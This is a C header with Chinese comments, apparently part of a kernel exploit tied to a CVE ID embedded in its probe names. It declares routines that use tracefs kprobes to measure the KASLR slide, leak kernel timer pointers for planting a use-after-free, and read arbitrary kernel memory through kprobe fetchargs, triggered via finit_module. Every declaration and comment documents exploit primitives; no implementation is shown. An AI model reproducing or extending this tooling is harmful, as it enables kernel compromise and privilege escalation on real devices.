#ifndef KPROBE_H
#define KPROBE_H

#include <stdint.h>

/* 必须先包含 kernel_offsets.h：KO_TIMER_ALLOC_PROBE_OFF 开关在这里定义，
 * 这样 kprobe.h 自身即可见开关，不依赖包含方的包含顺序。 */
#include "kernel_offsets.h"

/*
 * kprobe.h - nezha/popsicle 的 kprobe 读寄存器法
 *            （KO_TIMER_ALLOC_PROBE_OFF != 0 时由调用方选用）
 *
 * 通过 /sys/kernel/tracing/kprobe_events 动态插桩，直接读取 CPU 寄存器：
 *   - kprobe_measure_slide()          ：kprobe __arm64_sys_getpid 读 %pc，slide = ip - KO_LINK_GETPID
 *   - kprobe_leak_timer_ptrs()        ：kprobe do_timer_create+<off> 读 %x19，批量拿 timer 指针
 *   - kprobe_timer_probe_begin/collect：分阶段会话（timer 由子进程创建时用）
 *
 * 实现总是参与编译，是否走这条路只由 KO_TIMER_ALLOC_PROBE_OFF 决定。
 */

/* 测 KASLR slide。成功返回 0 并写入 *slide_out。 */
int kprobe_measure_slide(uint64_t *slide_out);

/* 批量泄露：probe 一次，创建最多 max 个 timer，读回所有 timer= 值到 ptrs。
 * 成功返回 0，实际读到的数量写入 *out_n。 */
int kprobe_leak_timer_ptrs(uint64_t *ptrs, int max, int *out_n);

/* 分阶段会话：用于 uaf_plant —— timer 由子进程 exec_fn 创建，
 * 所以把"插桩"和"读回"拆成两步。 */
struct kprobe_session {
	char group[64];
	char event[64];
	int active;
};

/* 插桩并开启 tracing（会清空 trace）。成功后 s->active=1。 */
int kprobe_timer_probe_begin(struct kprobe_session *s);

/* 关闭 tracing、按线程 tid 过滤读回所有 timer= 值到 ptrs（最多 max 个）、并拆除插桩。
 * tid < 0 表示不过滤线程。成功返回 0，数量写入 *out_n。 */
int kprobe_timer_probe_collect(struct kprobe_session *s, long tid,
			       uint64_t *ptrs, int max, int *out_n);

/* 中止会话：不读 trace，直接拆除插桩（s->active 为 0 时是空操作）。
 * begin 成功后任何不经过 collect 的失败路径都必须调用，否则
 * p:cve98260_<pid>/probe_* 与 rss_stat 上的 enable_event 会留在 tracefs。 */
int kprobe_timer_probe_abort(struct kprobe_session *s);

/* 清掉被强杀（SIGKILL/崩溃）的旧实例遗留的 p:cve98260_<pid>/* 探针，返回条数。
 * 只删 owner 已不存在的条目（本 pid 或 kill(pid,0)==ESRCH），仍活着的实例
 * 一律不动，避免打断并发运行的那一份。kprobe_timer_probe_begin() 会自动调用。 */
int kprobe_purge_stale(void);

/*
 * ---- 通用内核读：tracefs kprobe fetcharg ----
 *
 * 对 capable() 挂一条 kprobe，fetcharg wN=@0x<addr> 让内核在断点命中时代替
 * 用户态取 8 字节。只用私有实例 instances/sk98260，不影响别人的探针和全局 trace。
 * 用 finit_module(-1,"",0) 自触发，调用方无需 CAP_SYS_MODULE。
 *
 *   kread_batch：一次读 1~32 个地址（非原子，逐地址先后取）。0 成功 / -1 失败。
 *   kread_u64()：单地址；失败返回 0，无法与真值 0 区分，调用方需自行校验。
 *
 * 只在 euid=0 下可用：kprobe_events / instances 都是 root 的。
 */
int kread_batch(const uint64_t *addr, int n, uint64_t *out);
uint64_t kread_u64(uint64_t addr);

/* 销毁 kread 私有实例 instances/sk98260（含 buffer_size_kb / tracing_on），
 * 并清掉半途被强杀遗留的 sk98260<N> 事件。不是本进程创建的实例只清事件。 */
void kread_teardown(void);

#endif /* KPROBE_H */
